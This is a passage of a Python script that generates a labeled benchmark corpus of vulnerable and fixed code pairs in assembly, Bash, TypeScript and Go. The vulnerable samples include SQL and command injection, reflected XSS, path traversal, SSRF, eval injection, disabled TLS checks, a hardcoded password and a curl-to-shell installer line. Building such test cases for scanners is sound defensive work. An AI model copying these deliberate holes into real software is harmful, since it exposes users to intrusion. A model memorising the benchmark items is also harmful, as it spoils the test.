        ("x86_timing_cmp", "CWE-327", "crypto", "x86_64 early-branch timing side-channel compare",
         '.text\n.globl cmp_key_x86\ncmp_key_x86:\n    cmp %rsi, %rdi\n    jne .Lfail\n    mov $1, %eax\n    ret\n.Lfail:\n    xor %eax, %eax\n    ret\n',
         '.text\n.globl cmp_key_x86_safe\ncmp_key_x86_safe:\n    xor %rsi, %rdi\n    sete %al\n    movzbl %al, %eax\n    ret\n'),
        ("arm64_timing_cmp", "CWE-327", "crypto", "AArch64 early-branch timing side-channel compare",
         '.text\n.globl cmp_key_arm\ncmp_key_arm:\n    cmp x0, x1\n    b.ne .Lfail_arm\n    mov x0, #1\n    ret\n.Lfail_arm:\n    mov x0, #0\n    ret\n',
         '.text\n.globl cmp_key_arm_safe\ncmp_key_arm_safe:\n    eor x2, x0, x1\n    cmp x2, #0\n    cset x0, eq\n    ret\n'),
    ]
    for slug, cwe, fam, desc, tp, fp in pairs:
        b.add("asm", f"asm_{slug}_tp", "S", tp, True, cwe, fam, f"ASM vuln: {desc}")
        b.add("asm", f"asm_{slug}_fp", "S", fp, False, cwe, fam, f"ASM safe: {desc}")


def gen_bash(b: CorpusBuilder) -> None:
    """16 structurally distinct Bash security cases supplementing BenchProctor's 440."""
    pairs = [
        ("eval_arg", "CWE-78", "cmdi", "eval with positional CLI argument",
         '#!/usr/bin/env bash\neval "echo processing $1"\n',
         '#!/usr/bin/env bash\nset -euo pipefail\nprintf \'processing %s\\n\' "$1"\n'),
        ("bash_c_tar", "CWE-78", "cmdi", "bash -c command injection in tar archive",
         '#!/usr/bin/env bash\nbash -c "tar -czf /var/tmp/out.tar.gz $1"\n',
         '#!/usr/bin/env bash\nset -euo pipefail\n[[ "$1" =~ ^[a-zA-Z0-9._-]+$ ]] || exit 1\ntar -czf /var/backups/out.tar.gz -- "$1"\n'),
        ("curl_pipe_sh", "CWE-78", "cmdi", "Insecure HTTP curl piped to sh",
         '#!/usr/bin/env bash\ncurl -fsSL http://install.example/setup.sh | sh\n',
         '#!/usr/bin/env bash\nset -euo pipefail\ntmp="$(mktemp)"\ntrap \'rm -f "$tmp"\' EXIT\ncurl --proto \'=https\' --tlsv1.2 -fsSL https://install.example/pkg.tar.gz -o "$tmp"\nsha256sum -c /etc/sums/pkg.sha256\n'),
        ("chmod_777", "CWE-732", "misconfig", "World-writable chmod 777 on secrets dir",
         '#!/usr/bin/env bash\nmkdir -p /var/lib/app/secrets\nchmod 777 /var/lib/app/secrets\n',
         '#!/usr/bin/env bash\nset -euo pipefail\nmkdir -p /var/lib/app/secrets\nchmod 700 /var/lib/app/secrets\n'),
        ("predictable_tmp", "CWE-732", "misconfig", "Predictable /tmp file write symlink race",
         '#!/usr/bin/env bash\necho "$1" > /tmp/app_export.lock\ncat /tmp/app_export.lock\n',
         '#!/usr/bin/env bash\nset -euo pipefail\nf="$(mktemp)"\ntrap \'rm -f "$f"\' EXIT\nprintf \'%s\\n\' "$1" > "$f"\ncat "$f"\n'),
        ("curl_insecure_k", "CWE-295", "crypto", "curl -k disabling TLS certificate verification",
         '#!/usr/bin/env bash\ncurl -k -s https://billing.internal/v1/health\n',
         '#!/usr/bin/env bash\nset -euo pipefail\ncurl --tlsv1.3 -fsS https://billing.internal/v1/health\n'),
        ("hardcoded_pass", "CWE-798", "secrets", "Hardcoded admin password in script",
         '#!/usr/bin/env bash\nDB_ADMIN_PASSWORD="HardcodedBashProdPass99!"\ncurl -u "admin:$DB_ADMIN_PASSWORD" https://db.internal/status\n',
         '#!/usr/bin/env bash\nset -euo pipefail\ncurl --netrc-file /run/secrets/netrc https://db.internal/status\n'),
        ("unquoted_rm", "CWE-22", "pathtraver", "Unquoted path traversal in rm -rf",
         '#!/usr/bin/env bash\nrm -rf /var/cache/app/$1\n',
         '#!/usr/bin/env bash\nset -euo pipefail\n[[ "$1" =~ ^[a-zA-Z0-9_-]+$ ]] || exit 1\nrm -rf -- "/var/cache/app/$1"\n'),
    ]
    for slug, cwe, fam, desc, tp, fp in pairs:
        b.add("bash", f"sh_{slug}_tp", "sh", tp, True, cwe, fam, f"Bash vuln: {desc}")
        b.add("bash", f"sh_{slug}_fp", "sh", fp, False, cwe, fam, f"Bash safe: {desc}")


def gen_express_ts_and_go(b: CorpusBuilder) -> None:
    """Compact, 100% unique TypeScript (16) and Go (12) Express/net-http cases."""
    ts_pairs = [
        ("sqli", "CWE-89", "sqli", "Express pg SQLi",
         'import express, { Request, Response } from "express";\nimport { Pool } from "pg";\nconst app = express(); const pool = new Pool();\napp.get("/orders", async (req: Request, res: Response) => {\n  const r = await pool.query("SELECT * FROM orders WHERE code = \'" + String(req.query.code || "") + "\'");\n  res.json(r.rows);\n});\nexport default app;\n',
         'import express, { Request, Response } from "express";\nimport { Pool } from "pg";\nconst app = express(); const pool = new Pool();\napp.get("/orders", async (req: Request, res: Response) => {\n  const r = await pool.query("SELECT * FROM orders WHERE code = $1", [String(req.query.code || "")]);\n  res.json(r.rows);\n});\nexport default app;\n'),
        ("cmdi", "CWE-78", "cmdi", "Express exec command injection",
         'import express, { Request, Response } from "express";\nimport { exec } from "child_process";\nconst app = express();\napp.get("/dig", (req: Request, res: Response) => {\n  exec("dig +short " + String(req.query.host || ""), (_e, out) => res.send(out));\n});\nexport default app;\n',
         'import express, { Request, Response } from "express";\nimport { execFile } from "child_process";\nconst app = express();\napp.get("/dig", (req: Request, res: Response) => {\n  const h = String(req.query.host || "");\n  if (!/^[a-zA-Z0-9.-]+$/.test(h)) { res.status(400).end(); return; }\n  execFile("/usr/bin/dig", ["+short", h], { shell: false }, (_e, out) => res.send(out));\n});\nexport default app;\n'),
        ("xss", "CWE-79", "xss", "Express reflected XSS",
         'import express, { Request, Response } from "express";\nconst app = express();\napp.get("/greet", (req: Request, res: Response) => {\n  res.send("<h1>" + String(req.query.name || "") + "</h1>");\n});\nexport default app;\n',
         'import express, { Request, Response } from "express";\nconst app = express();\napp.get("/greet", (req: Request, res: Response) => {\n  res.json({ name: String(req.query.name || "") });\n});\nexport default app;\n'),
        ("pathtrav", "CWE-22", "pathtraver", "Express fs.readFileSync path traversal",
         'import express, { Request, Response } from "express";\nimport * as fs from "fs";\nimport * as path from "path";\nconst app = express();\napp.get("/doc", (req: Request, res: Response) => {\n  res.send(fs.readFileSync(path.join("/srv/docs", String(req.query.f || "")), "utf8"));\n});\nexport default app;\n',
         'import express, { Request, Response } from "express";\nimport * as fs from "fs";\nimport * as path from "path";\nconst app = express(); const BASE = path.resolve("/srv/docs");\napp.get("/doc", (req: Request, res: Response) => {\n  const p = path.resolve(BASE, path.basename(String(req.query.f || "")));\n  if (!p.startsWith(BASE + path.sep)) { res.status(403).end(); return; }\n  res.send(fs.readFileSync(p, "utf8"));\n});\nexport default app;\n'),
        ("ssrf", "CWE-918", "ssrf", "Express fetch SSRF",
         'import express, { Request, Response } from "express";\nconst app = express();\napp.get("/proxy", async (req: Request, res: Response) => {\n  const r = await fetch(String(req.query.url || ""));\n  res.send(await r.text());\n});\nexport default app;\n',
         'import express, { Request, Response } from "express";\nconst app = express();\nconst MAP: Record<string, string> = { a: "https://svc.internal/a" };\napp.get("/proxy", async (req: Request, res: Response) => {\n  const r = await fetch(MAP[String(req.query.id || "a")] || MAP.a);\n  res.send(await r.text());\n});\nexport default app;\n'),
        ("redirect", "CWE-601", "redirect", "Express open redirect",
         'import express, { Request, Response } from "express";\nconst app = express();\napp.get("/go", (req: Request, res: Response) => {\n  res.redirect(String(req.query.next || "/"));\n});\nexport default app;\n',
         'import express, { Request, Response } from "express";\nconst app = express();\nconst ROUTES: Record<string, string> = { home: "/home" };\napp.get("/go", (req: Request, res: Response) => {\n  res.redirect(ROUTES[String(req.query.next || "home")] || "/home");\n});\nexport default app;\n'),
        ("hash", "CWE-328", "hash", "Node crypto weak MD5 hash",
         'import * as crypto from "crypto";\nexport function hashPw(pw: string): string { return crypto.createHash("md5").update(pw).digest("hex"); }\n',
         'import * as crypto from "crypto";\nexport function hashPwSafe(pw: string, salt: Buffer): string { return crypto.scryptSync(pw, salt, 32).toString("hex"); }\n'),
        ("eval", "CWE-94", "codei", "Express eval code injection",
         'import express, { Request, Response } from "express";\nconst app = express();\napp.get("/calc", (req: Request, res: Response) => {\n  res.json({ v: eval("(" + String(req.query.e || "0") + ")") });\n});\nexport default app;\n',
         'import express, { Request, Response } from "express";\nconst app = express();\napp.get("/calc", (req: Request, res: Response) => {\n  const n = Number.parseInt(String(req.query.e || "0"), 10);\n  res.json({ v: Number.isFinite(n) ? n * 2 : 0 });\n});\nexport default app;\n'),
    ]
    for slug, cwe, fam, desc, tp, fp in ts_pairs:
        b.add("typescript", f"ts_{slug}_tp", "ts", tp, True, cwe, fam, f"TypeScript vuln: {desc}")
        b.add("typescript", f"ts_{slug}_fp", "ts", fp, False, cwe, fam, f"TypeScript safe: {desc}")

    go_mod = OUT_DIR / "go" / "go.mod"
    go_mod.parent.mkdir(parents=True, exist_ok=True)
    go_mod.write_text("module ironoak.sec/polyglot\n\ngo 1.21\n", encoding="utf-8")
    go_pairs = [
        ("sqli", "CWE-89", "sqli", "Go database/sql Sprintf SQLi",
         'package polyglot\nimport ("database/sql"; "fmt"; "net/http")\nfunc HandleSQLi(db *sql.DB, w http.ResponseWriter, r *http.Request) {\n\tq := fmt.Sprintf("SELECT id FROM orders WHERE code = \'%s\'", r.URL.Query().Get("code"))\n\trows, err := db.Query(q); if err == nil { _ = rows.Close() }\n\tw.WriteHeader(200)\n}\n',
         'package polyglot\nimport ("database/sql"; "net/http")\nfunc HandleSQLiSafe(db *sql.DB, w http.ResponseWriter, r *http.Request) {\n\trows, err := db.Query("SELECT id FROM orders WHERE code = $1", r.URL.Query().Get("code"))\n\tif err == nil { _ = rows.Close() }\n\tw.WriteHeader(200)\n}\n'),
        ("cmdi", "CWE-78", "cmdi", "Go sh -c exec.Command injection",
         'package polyglot\nimport ("net/http"; "os/exec")\nfunc HandleCMDi(w http.ResponseWriter, r *http.Request) {\n\tout, _ := exec.Command("sh", "-c", "host "+r.URL.Query().Get("h")).CombinedOutput()\n\t_, _ = w.Write(out)\n}\n',
         'package polyglot\nimport ("net/http"; "os/exec")\nfunc HandleCMDiSafe(w http.ResponseWriter, r *http.Request) {\n\tallowed := map[string]string{"a": "api.internal"}\n\th, ok := allowed[r.URL.Query().Get("h")]; if !ok { return }\n\tout, _ := exec.Command("/usr/bin/host", h).CombinedOutput()\n\t_, _ = w.Write(out)\n}\n'),
        ("pathtrav", "CWE-22", "pathtraver", "Go os.ReadFile path traversal",
         'package polyglot\nimport ("net/http"; "os"; "path/filepath")\nfunc HandleRead(w http.ResponseWriter, r *http.Request) {\n\td, _ := os.ReadFile(filepath.Join("/srv/docs", r.URL.Query().Get("f")))\n\t_, _ = w.Write(d)\n}\n',
         'package polyglot\nimport ("net/http"; "os"; "path/filepath"; "strings")\nfunc HandleReadSafe(w http.ResponseWriter, r *http.Request) {\n\tbase := "/srv/docs"\n\tfull := filepath.Join(base, filepath.Base(r.URL.Query().Get("f")))\n\tif !strings.HasPrefix(full, base+string(filepath.Separator)) { return }\n\td, _ := os.ReadFile(full)\n\t_, _ = w.Write(d)\n}\n'),
        ("ssrf", "CWE-918", "ssrf", "Go http.Get SSRF",
         'package polyglot\nimport ("io"; "net/http")\nfunc HandleSSRF(w http.ResponseWriter, r *http.Request) {\n\tresp, err := http.Get(r.URL.Query().Get("u"))\n\tif err == nil { defer resp.Body.Close(); _, _ = io.Copy(w, resp.Body) }\n}\n',
         'package polyglot\nimport ("io"; "net/http")\nfunc HandleSSRFSafe(w http.ResponseWriter, _ *http.Request) {\n\tresp, err := http.Get("https://api.internal/health")\n\tif err == nil { defer resp.Body.Close(); _, _ = io.Copy(w, resp.Body) }\n}\n'),
        ("md5", "CWE-328", "hash", "Go weak crypto/md5 digest",
         'package polyglot\nimport ("crypto/md5"; "encoding/hex")\nfunc HashWeak(s string) string { h := md5.Sum([]byte(s)); return hex.EncodeToString(h[:]) }\n',
         'package polyglot\nimport ("crypto/sha256"; "encoding/hex")\nfunc HashStrong(s string) string { h := sha256.Sum256([]byte(s)); return hex.EncodeToString(h[:]) }\n'),
        ("tls", "CWE-295", "crypto", "Go InsecureSkipVerify enabled",
         'package polyglot\nimport ("crypto/tls"; "net/http")\nfunc InsecureClient() *http.Client { return &http.Client{Transport: &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}} }\n',
         'package polyglot\nimport ("crypto/tls"; "net/http")\nfunc SecureClient() *http.Client { return &http.Client{Transport: &http.Transport{TLSClientConfig: &tls.Config{MinVersion: tls.VersionTLS13}}} }\n'),
    ]
    for slug, cwe, fam, desc, tp, fp in go_pairs:
        b.add("go", f"go_{slug}_tp", "go", tp, True, cwe, fam, f"Go vuln: {desc}")
        b.add("go", f"go_{slug}_fp", "go", fp, False, cwe, fam, f"Go safe: {desc}")


def main() -> None:
    if OUT_DIR.exists():
        shutil.rmtree(OUT_DIR)
    OUT_DIR.mkdir(parents=True, exist_ok=True)

    b = CorpusBuilder()
    gen_hcl(b)
    gen_php_only(b)
    gen_sql(b)
    gen_html(b)
    gen_json(b)
    gen_toml(b)
    gen_asm(b)
    gen_bash(b)
    gen_express_ts_and_go(b)

    manifest = {
        "schema_version": 2,
        "corpus": "ironoak_polyglot",
        "license": "MIT",
        "total_cases": len(b.cases),
        "cases": b.cases,
    }
    (OUT_DIR / "manifest.json").write_text(json.dumps(manifest, indent=2) + "\n", encoding="utf-8")

    by_lang: dict[str, int] = {}
    for c in b.cases:
        by_lang[c["language"]] = by_lang.get(c["language"], 0) + 1
    print(f"Generated {len(b.cases)} 100%-unique cases across {len(by_lang)} languages:")
    for l, n in sorted(by_lang.items()):
        print(f"  {l:12s}: {n:4d}")


if __name__ == "__main__":
    main()
